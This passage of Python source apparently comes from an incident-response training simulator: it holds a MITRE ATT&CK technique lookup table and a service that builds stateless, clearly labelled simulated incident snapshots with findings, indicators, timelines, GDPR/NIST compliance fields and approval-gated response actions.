            b"2026-10-04T20:32:00Z [APPROVAL] Change Ticket CHG-88204 verified: Approved window 20:00-22:00 UTC\n"
        ),
        "raw_input": (
            "20:30 Perimeter IDS alerted on port scan from 10.0.99.5.\n"
            "20:32 Cross-reference confirmed source IP is authorized enterprise vulnerability scanner.\n"
            "20:35 Approved change ticket CHG-88204 confirmed active."
        ),
    },
]


TECHNIQUE_METADATA: dict[str, tuple[str, str, str]] = {
    "T1005": ("Data from Local System", "Collection", "Sensitive files harvested from endpoint storage."),
    "T1020": ("Automated Exfiltration", "Exfiltration", "Automated routine staging and transferring collected files."),
    "T1021.002": ("SMB/Windows Admin Shares", "Lateral Movement", "Lateral traversal via internal SMB file shares."),
    "T1041": ("Exfiltration Over C2 Channel", "Exfiltration", "Data transmitted over existing command channel."),
    "T1048": ("Exfiltration Over Alternative Protocol", "Exfiltration", "Data egress via non-standard or alternative protocol."),
    "T1048.003": ("Exfiltration Over Unencrypted Non-C2", "Exfiltration", "Data transfer over external web or file transfer service."),
    "T1052.001": ("Exfiltration to Removable Media", "Exfiltration", "Direct copy of sensitive files to physical USB drive."),
    "T1053.005": ("Scheduled Task", "Execution / Persistence", "Cron or Task Scheduler configured for persistence."),
    "T1055": ("Process Injection", "Defense Evasion / Privilege Escalation", "Code injected into legitimate host process."),
    "T1059": ("Command and Scripting Interpreter", "Execution", "Shell or command processor invoked by attacker."),
    "T1059.001": ("PowerShell", "Execution", "PowerShell script or command execution detected."),
    "T1059.004": ("Unix Shell", "Execution", "Bash or sh interactive commands executed."),
    "T1071.001": ("Web Protocols", "Command and Control", "HTTP/HTTPS communication to external IP/domain."),
    "T1078": ("Valid Accounts", "Defense Evasion / Initial Access", "Abuse of legitimate credentials or service accounts."),
    "T1078.001": ("Default Accounts", "Initial Access", "Use of factory default credentials."),
    "T1078.004": ("Cloud Accounts", "Defense Evasion", "Compromised cloud identity access token or console."),
    "T1082": ("System Information Discovery", "Discovery", "Hardware and OS architecture enumerated."),
    "T1083": ("File and Directory Discovery", "Discovery", "Searching local filesystem for sensitive targets."),
    "T1098": ("Account Manipulation", "Persistence", "Privileges added or secondary credentials provisioned."),
    "T1110": ("Brute Force", "Credential Access", "Multiple consecutive failed authentications observed."),
    "T1114.003": ("Email Forwarding Rule", "Collection", "Hidden forwarding rule routing messages to external inbox."),
    "T1190": ("Exploit Public-Facing Application", "Initial Access", "Web application vulnerability leveraged for remote execution."),
    "T1195.002": ("Compromise Software Supply Chain", "Initial Access", "Malicious code injected via upstream third-party package."),
    "T1199": ("Trusted Relationship", "Initial Access", "Breach originating through third-party vendor connection."),
    "T1200": ("Hardware Additions", "Initial Access", "Unauthorized device physically attached to enterprise asset."),
    "T1204.002": ("Malicious File Execution", "Execution", "Victim executed weaponized file payload."),
    "T1484": ("Domain Policy Modification", "Defense Evasion", "Group policy or domain trusts modified."),
    "T1486": ("Data Encrypted for Impact", "Impact", "Ransomware cryptographic payload executing across volumes."),
    "T1490": ("Inhibit System Recovery", "Impact", "Volume shadow copies deleted or recovery disabled."),
    "T1498.001": ("Direct Network Flood", "Impact", "Volumetric packet flooding saturating network links."),
    "T1499.002": ("Endpoint Denial of Service: Service Exhaustion", "Impact", "Resource exhaustion attacking application availability."),
    "T1505.001": ("Web Shell", "Persistence", "Backdoor script placed on web server."),
    "T1528": ("Steal Application Access Token", "Credential Access", "OAuth or API token hijacked by malicious application."),
    "T1530": ("Data from Cloud Storage / DB", "Collection", "Direct automated queries against sensitive datastores."),
    "T1534": ("Internal Spearphishing", "Lateral Movement", "Hijacked email account used to lure internal colleagues."),
    "T1550.001": ("Application Access Token", "Defense Evasion", "Abuse of stolen API or OAuth bearer token."),
    "T1552.001": ("Credentials in Files", "Credential Access", "Plaintext passwords discovered in scripts or configs."),
    "T1552.007": ("Secret in Cloud Repositories", "Credential Access", "Exposed API keys found in public repository."),
    "T1556": ("Modify Authentication Process", "Credential Access", "Interception of MFA tokens or session authentication."),
    "T1560.001": ("Archive via Utility", "Collection", "Staging compressed archive via zip/tar/7z."),
    "T1562.008": ("Disable Cloud Audit Logging", "Defense Evasion", "Cloud trail or telemetry disabled to obscure footprints."),
    "T1565.001": ("Stored Data Manipulation", "Impact", "Unauthorized modification of database records."),
    "T1566.001": ("Spearphishing Attachment", "Initial Access", "Inbound email containing weaponized attachment."),
    "T1566.002": ("Spearphishing Link", "Initial Access", "Inbound email directing user to adversary proxy."),
    "T1567.002": ("Exfiltration to Cloud Storage", "Exfiltration", "Direct export to adversary-controlled cloud bucket."),
    "T1570": ("Lateral Tool Transfer", "Lateral Movement", "Files transferred between hosts within the perimeter."),
    "T1657": ("Financial Theft", "Impact", "Fraudulent transaction routing or wire redirection."),
}


class ScenariosService:
    @classmethod
    def get_catalog(cls) -> list[dict[str, Any]]:
        """Return metadata for all 19 available simulation scenarios."""
        return [
            {
                "id": s["id"],
                "scenario_key": s["scenario_key"],
                "title": s["title"],
                "category": s["category"],
                "severity": s["severity"],
                "incident_type": s["incident_type"],
                "threat_vector": s["threat_vector"],
                "description": s["description"],
                "mitre_techniques": s["mitre_techniques"],
                "triggers_gdpr": s["triggers_gdpr"],
                "recommended_action": s["recommended_action"],
            }
            for s in SCENARIOS_CATALOG
        ]

    @classmethod
    def resolve_scenario(cls, scenario_id: str) -> dict[str, Any]:
        """Find matching scenario definition from catalog or raise 404."""
        matched = next(
            (s for s in SCENARIOS_CATALOG if s["scenario_key"] == scenario_id or s["id"] == scenario_id),
            None,
        )
        if not matched:
            alias_map = {
                "credential-compromise": "credential_compromise_data_exposure",
                "ransomware-outbreak": "ransomware",
                "cloud-api-leak": "cloud_account_compromise",
                "supply-chain-backdoor": "third_party_compromise",
                "insider-exfiltration": "insider_data_theft",
                "bec-financial-fraud": "business_email_compromise",
                "ddos-smokescreen": "ddos",
                "demo-scenario-01": "credential_compromise_data_exposure",
                "scenario-01": "credential_compromise_data_exposure",
            }
            mapped_key = alias_map.get(scenario_id)
            if mapped_key:
                matched = next(
                    (s for s in SCENARIOS_CATALOG if s["scenario_key"] == mapped_key or s["id"] == mapped_key),
                    None,
                )

        if not matched and scenario_id.isdigit():
            idx = int(scenario_id)
            if 0 <= idx < len(SCENARIOS_CATALOG):
                matched = SCENARIOS_CATALOG[idx]

        if not matched:
            raise HTTPException(
                status_code=status.HTTP_404_NOT_FOUND,
                detail=f"Scenario '{scenario_id}' not found in simulation catalog.",
            )
        return matched

    @classmethod
    def get_scenario_workbench_snapshot(
        cls,
        scenario_id: str,
        is_public: bool = False,
    ) -> dict[str, Any]:
        """
        Return a rich, completely stateless Scenario Workbench snapshot for demonstration
        or training simulation.
        Does NOT create or modify any database records.
        """
        scn = cls.resolve_scenario(scenario_id)
        now = datetime.now(UTC)
        elapsed = scn.get("elapsed_minutes", 15)
        awareness_dt = now - timedelta(minutes=elapsed)
        deadline_dt = awareness_dt + timedelta(hours=72)
        diff_hours = max(0.0, (deadline_dt - now).total_seconds() / 3600.0)

        # Severity score and confidence
        sev_map = {
            "CRITICAL": 9.5,
            "HIGH": 7.8,
            "MEDIUM": 5.5,
            "LOW": 3.2,
        }
        score = sev_map.get(scn["severity"], 7.5)

        # In-memory evidence digest
        ev_content = scn.get("evidence_content", b"")
        ev_sha256 = hashlib.sha256(ev_content).hexdigest()
        ev_excerpt = ev_content[:400].decode("utf-8", errors="replace")

        # Map MITRE techniques
        techniques = []
        for t_id in scn.get("mitre_techniques", []):
            if t_id in TECHNIQUE_METADATA:
                name, tactic, rationale = TECHNIQUE_METADATA[t_id]
            else:
                name = f"Technique {t_id}"
                tactic = "Execution"
                rationale = f"Observed in {scn['title']} behavior profile."
            techniques.append(
                {
                    "technique_id": t_id,
                    "name": name,
                    "tactic": tactic,
                    "confidence": "HIGH",
                    "rationale": rationale,
                }
            )

        # Indicators
        extracted = DemoAnalysisEngine._extract_indicators(
            scn.get("raw_input", "") + " " + scn.get("threat_vector", "")
        )
        iocs = []
        ioc_idx = 1
        for ip in extracted.get("ips", []):
            iocs.append(
                {
                    "id": f"ioc-{ioc_idx}",
                    "ioc_type": "IP",
                    "value": ip,
                    "confidence": "HIGH",
                    "context": "Simulated attacker origin or destination IP",
                }
            )
            ioc_idx += 1
        for user in extracted.get("identities", []):
            iocs.append(
                {
                    "id": f"ioc-{ioc_idx}",
                    "ioc_type": "USER_ACCOUNT",
                    "value": user,
                    "confidence": "HIGH",
                    "context": "Simulated target or compromised user identity",
                }
            )
            ioc_idx += 1
        for fl in extracted.get("hashes", []):
            iocs.append(
                {
                    "id": f"ioc-{ioc_idx}",
                    "ioc_type": "FILE_HASH",
                    "value": fl,
                    "confidence": "HIGH",
                    "context": "Simulated payload cryptographic signature",
                }
            )
            ioc_idx += 1
        if not iocs:
            iocs.append(
                {
                    "id": "ioc-1",
                    "ioc_type": "FILE",
                    "value": scn.get("evidence_filename", "artifact.log"),
                    "confidence": "HIGH",
                    "context": "Simulated evidence capture",
                }
            )

        # Findings
        findings = [
            {
                "id": "f-1",
                "title": f"Primary Vector: {scn['category']}",
                "description": scn["description"],
                "severity": scn["severity"],
                "confidence": "HIGH",
                "category": scn["incident_type"],
                "source_reference": "Synthetic Telemetry Analysis",
            },
            {
                "id": "f-2",
                "title": "Adversary Tactic & Execution Signal",
                "description": scn["threat_vector"],
                "severity": "HIGH" if scn["severity"] == "CRITICAL" else scn["severity"],
                "confidence": "HIGH",
                "category": "DETECTION",
                "source_reference": "NIST SP 800-61 Rev. 3 Phase Analysis",
            },
            {
                "id": "f-3",
                "title": "Mitigation Target Identification",
                "description": f"Recommended playbook response: {scn['recommended_action']}",
                "severity": "MEDIUM",
                "confidence": "HIGH",
                "category": "RESPONSE_PLANNING",
                "source_reference": "Automated IR Playbook Matching",
            },
        ]

        # Attack graph
        graph_nodes = [
            {"id": "adversary", "type": "adversary", "label": "External Threat Actor"},
            {"id": "ingress", "type": "network", "label": "Perimeter Ingress"},
            {
                "id": "vector",
                "type": "technique",
                "label": techniques[0]["name"] if techniques else "Attack Vector",
            },
            {"id": "target", "type": "asset", "label": f"{scn['category']} Target"},
            {"id": "artifact", "type": "artifact", "label": scn.get("evidence_filename", "artifact.log")},
        ]
        graph_edges = [
            {"source": "adversary", "target": "ingress", "label": "Inbound Connection"},
            {"source": "ingress", "target": "vector", "label": "Exploitation Attempt"},
            {"source": "vector", "target": "target", "label": "Impact / Lateral Access"},
            {"source": "target", "target": "artifact", "label": "Forensic Footprint"},
        ]

        # Deterministic simulation timeline
        h1 = hashlib.sha256(f"{scn['id']}-intake".encode()).hexdigest()
        h2 = hashlib.sha256(f"{h1}-triage".encode()).hexdigest()
        h3 = hashlib.sha256(f"{h2}-evidence".encode()).hexdigest()
        h4 = hashlib.sha256(f"{h3}-compliance".encode()).hexdigest()

        timeline = [
            {
                "sequence_number": 1,
                "event_type": "INTAKE",
                "action": "INCIDENT_INGEST",
                "actor": "SIEM_AUTOMATION",
                "timestamp": awareness_dt.isoformat(),
                "block_hash": h1,
                "description": f"Simulated incident intake generated from synthetic scenario: {scn['title']}.",
                "is_simulated": True,
            },
            {
                "sequence_number": 2,
                "event_type": "FORENSIC_TRIAGE",
                "action": "AI_TRIAGE_COMPLETE",
                "actor": "AI_ORCHESTRATOR",
                "timestamp": (awareness_dt + timedelta(minutes=2)).isoformat(),
                "block_hash": h2,
                "description": f"Automated triage executed. Type: {scn['incident_type']}. Severity: {scn['severity']} (Score: {score}).",
                "is_simulated": True,
            },
            {
                "sequence_number": 3,
                "event_type": "EVIDENCE",
                "action": "EVIDENCE_PRESERVED",
                "actor": "SIMULATION_SENSOR",
                "timestamp": (awareness_dt + timedelta(minutes=5)).isoformat(),
                "block_hash": h3,
                "description": f"Synthetic evidence '{scn['evidence_filename']}' verified in memory (SHA-256: {ev_sha256[:12]}...).",
                "is_simulated": True,
            },
            {
                "sequence_number": 4,
                "event_type": "COMPLIANCE",
                "action": "GDPR_ARTICLE_33_EVALUATION" if scn["triggers_gdpr"] else "NIST_SP_800_61_R3_GATE",
                "actor": "COMPLIANCE_ENGINE",
                "timestamp": (awareness_dt + timedelta(minutes=8)).isoformat(),
                "block_hash": h4,
                "description": (
                    "Statutory GDPR Article 33 trigger confirmed. 72-hour countdown clock initiated."
                    if scn["triggers_gdpr"]
                    else "Internal containment phase progression validated against NIST SP 800-61 Rev. 3 exit gates."
                ),
                "is_simulated": True,
            },
        ]

        # Simulated response actions
        primary_action = (
            scn["recommended_action"].split(",")[0].strip()
            if "," in scn["recommended_action"]
            else scn["recommended_action"]
        )
        resp_actions = [
            {
                "id": "resp-sim-01",
                "action": primary_action,
                "action_type": "CONTAINMENT",
                "target": f"{scn['category']} Scope",
                "why": "Disrupt active adversarial lateral progression and safeguard sensitive enterprise assets.",
                "evidence": f"Confirmed indicators of {scn['incident_type']} matching MITRE {scn['mitre_techniques'][0] if scn['mitre_techniques'] else 'T1078'}.",
                "inference": "High probability of further operational compromise without immediate perimeter isolation.",
                "risk": "HIGH" if scn["severity"] == "CRITICAL" else "MEDIUM",
                "priority": "P1",
                "nist_phase": "CONTAINMENT",
                "attack_technique": scn["mitre_techniques"][0] if scn["mitre_techniques"] else "T1078",
                "confidence": "HIGH",
                "approval_required": True,
                "safety_disclaimer": "SIMULATED ACTION — No production system was modified.",
                "status": "PENDING_APPROVAL",
                "is_simulated": True,
            },
            {
                "id": "resp-sim-02",
                "action": "Preserve Forensic Memory and System Snapshots",
                "action_type": "FORENSIC_PRESERVATION",
                "target": "Impacted Endpoints & Servers",
                "why": "Capture volatile RAM and network socket tables for chain-of-custody verification.",
                "evidence": "Observed execution artifacts and external network connection traces.",
                "inference": "Volatile memory contains decryption keys or process injection traces.",
                "risk": "LOW",
                "priority": "P2",
                "nist_phase": "DETECTION_AND_ANALYSIS",
                "attack_technique": "T1005",
                "confidence": "HIGH",
                "approval_required": False,
                "safety_disclaimer": "SIMULATED ACTION — No production system was modified.",
                "status": "APPROVED",
                "is_simulated": True,
            },
            {
                "id": "resp-sim-03",
                "action": "Verify Perimeter Access Control Lists & Credentials",
                "action_type": "ACCESS_HARDENING",
                "target": "Identity & Gateway Policies",
                "why": "Prevent re-entry through identical attack vector after initial containment.",
                "evidence": "Known initial access vector logged in synthetic audit stream.",
                "inference": "Adversary may retain secondary persistence mechanisms.",
                "risk": "LOW",
                "priority": "P3",
                "nist_phase": "POST_INCIDENT",
                "attack_technique": "T1078",
                "confidence": "HIGH",
                "approval_required": False,
                "safety_disclaimer": "SIMULATED ACTION — No production system was modified.",
                "status": "APPROVED",
                "is_simulated": True,
            },
        ]

        # Use demo-scenario-01 id for public demo compatibility
        snapshot_id = "demo-scenario-01" if is_public else scn["id"]

        return {
            "id": snapshot_id,
            "scenario_key": scn["scenario_key"],
            "title": scn["title"],
            "category": scn["category"],
            "severity": scn["severity"],
            "severity_score": score,
            "severity_confidence": "HIGH",
            "severity_rationale": f"Assessed as {scn['severity']} severity (Score: {score}/10.0, Confidence: HIGH) based on synthetic threat indicators: {scn['threat_vector']}",
            "severity_factors": [
                {
                    "factor_id": f"FACTOR_{scn['incident_type']}",
                    "name": scn["category"],
                    "weight": 3.0,
                    "matched_keywords": scn.get("mitre_techniques", []),
                    "description": scn["description"],
                }
            ],
            "incident_type": scn["incident_type"],
            "threat_vector": scn["threat_vector"],
            "description": scn["description"],
            "raw_input": scn["raw_input"],
            "recommended_action": scn["recommended_action"],
            "triggers_gdpr": scn["triggers_gdpr"],
            "status": "SIMULATION",
            "challenge_nist_phase": "DETECTION_AND_ANALYSIS",
            "owner": "Simulation Workspace",
            "awareness_timestamp": awareness_dt.isoformat(),
            "deadline_timestamp": deadline_dt.isoformat(),
            "is_archived": False,
            "is_demo": is_public,
            "read_only": is_public,
            "simulation_disclaimer": "SIMULATED ACTION — No production system was modified.",
            "triage": {
                "executive_summary": f"Simulated analysis for {scn['title']}: {scn['description']}",
                "threat_vector": scn["threat_vector"],
                "recommended_strategy": scn["recommended_action"],
                "confidence": 0.95,
                "evidence": [
                    f"Synthetic telemetry stream: {scn['raw_input'].splitlines()[0] if scn['raw_input'] else scn['description']}",
                    f"Forensic artifact: {scn['evidence_filename']} ({scn['evidence_type']})",
                ],
                "inferences": [
                    f"Observed pattern matching {scn['incident_type']} adversary behavior profile.",
                    f"Potential operational exposure within {scn['category']} scope.",
                ],
                "recommendations": [
                    scn["recommended_action"],
                    "Execute simulated dual-control response approval workflow.",
                ],
            },
            "findings": findings,
            "iocs": iocs,
            "techniques": techniques,
            "attack_graph": {
                "nodes": graph_nodes,
                "edges": graph_edges,
            },
            "evidence": [
                {
                    "id": f"ev-{scn['id']}",
                    "filename": scn["evidence_filename"],
                    "file_type": scn["evidence_type"],
                    "size_bytes": len(ev_content),
                    "sha256": ev_sha256,
                    "description": scn["evidence_description"],
                    "collector": "SOC_SENSOR_SIMULATOR",
                    "collected_at": awareness_dt.isoformat(),
                    "excerpt": ev_excerpt,
                    "is_simulated": True,
                    "storage_status": "IN_MEMORY_ONLY",
                }
            ],
            "timeline": timeline,
            "compliance": {
                "framework": "EU_GDPR" if scn["triggers_gdpr"] else "NIST_SP_800_61_R3",
                "jurisdiction": "EU_GDPR" if scn["triggers_gdpr"] else "INTERNAL",
                "organization_role": "CONTROLLER",
                "personal_data_involvement": scn["triggers_gdpr"],
                "breach_confirmation": scn["triggers_gdpr"],
                "risk_to_individuals": "HIGH" if scn["severity"] == "CRITICAL" else "MEDIUM",
                "requires_notification": scn["triggers_gdpr"],
                "awareness_timestamp": awareness_dt.isoformat(),
                "deadline_timestamp": deadline_dt.isoformat(),
                "regulatory_authority": "Data Protection Commission (DPC)" if scn["triggers_gdpr"] else "N/A",
                "status": "ACTION REQUIRED" if scn["triggers_gdpr"] else "INTERNAL RESOLUTION",
                "clock_hours_remaining": round(diff_hours, 1) if scn["triggers_gdpr"] else 72.0,
                "required_action": (
                    "Prepare supervisory notification dossier, quantify affected data subjects, and coordinate formal filing with Data Protection Officer (DPO)."
                    if scn["triggers_gdpr"]
                    else "Internal enterprise containment and post-incident review."
                ),
                "legal_disclaimer": "This is an operational compliance aid, not legal advice. Final legal and regulatory determinations require authorized organizational/legal review.",
            },
            "response_actions": resp_actions,
            "report_available": True,
            # Backward-compatibility fields:
            "incident_id": snapshot_id,
            "incident_status": "SIMULATION",
            "message": f"Scenario '{scn['title']}' loaded in stateless simulation mode.",
        }

    @classmethod
    async def load_scenario(
        cls,
        scenario_id: str,
        session: Any = None,
        current_user: Any = None,
    ) -> dict[str, Any]:
        """
        Stateless simulation loader. Returns scenario snapshot without creating any Incident
        or database rows.
        """
        return cls.get_scenario_workbench_snapshot(scenario_id, is_public=False)

    @classmethod
    async def load_flagship_demo(
        cls,
        session: Any = None,
        current_user: Any = None,
    ) -> dict[str, Any]:
        """Load the official Flagship Demo Scenario snapshot statelessly."""
        return cls.get_scenario_workbench_snapshot("credential_compromise_data_exposure", is_public=False)

    @classmethod
    def get_public_demo_snapshot(cls) -> dict[str, Any]:
        """Return a sanitized, deterministic, read-only demonstration snapshot of Flagship Scenario #1."""
        return cls.get_scenario_workbench_snapshot("credential_compromise_data_exposure", is_public=True)

    @classmethod
    async def simulate_triage(cls, scenario_id: str) -> dict[str, Any]:
        """Run stateless AI triage simulation against scenario raw input without DB persistence."""
        scn = cls.resolve_scenario(scenario_id)
        engine = DemoAnalysisEngine()
        metadata = {
            "title": scn["title"],
            "incident_type": scn["incident_type"],
            "severity": scn["severity"],
        }
        res = await engine.triage(scn["raw_input"], metadata)
        return {
            "status": "success",
            "is_simulated": True,
            "scenario_id": scn["id"],
            "triage": {
                "executive_summary": res.executive_summary,
                "threat_vector": scn["threat_vector"],
                "recommended_strategy": scn["recommended_action"],
                "confidence": 0.95,
                "evidence": res.observed_behaviors or [scn["description"]],
                "inferences": res.hypotheses or ["Adversary pattern detected across synthetic telemetry."],
                "recommendations": res.immediate_recommendations or [scn["recommended_action"]],
            },
            "simulation_disclaimer": "SIMULATED ACTION — No production system was modified.",
        }

    @classmethod
    async def simulate_investigate(cls, scenario_id: str) -> dict[str, Any]:
        """Run stateless AI investigation simulation against scenario data without DB persistence."""
        scn = cls.resolve_scenario(scenario_id)
        snapshot = cls.get_scenario_workbench_snapshot(scenario_id, is_public=False)
        return {
            "status": "success",
            "is_simulated": True,
            "scenario_id": scn["id"],
            "findings": snapshot["findings"],
            "iocs": snapshot["iocs"],
            "techniques": snapshot["techniques"],
            "attack_graph": snapshot["attack_graph"],
            "simulation_disclaimer": "SIMULATED ACTION — No production system was modified.",
        }

    @classmethod
    async def seed_all_scenarios(
        cls,
        session: Any = None,
        current_user: Any = None,
    ) -> list[dict[str, Any]]:
        """Deprecated: Return stateless scenario descriptors without creating persistent incidents."""
        return [
            {"scenario": s["id"], "id": s["id"], "title": s["title"], "status": "simulated"}
            for s in SCENARIOS_CATALOG[:3]
        ]
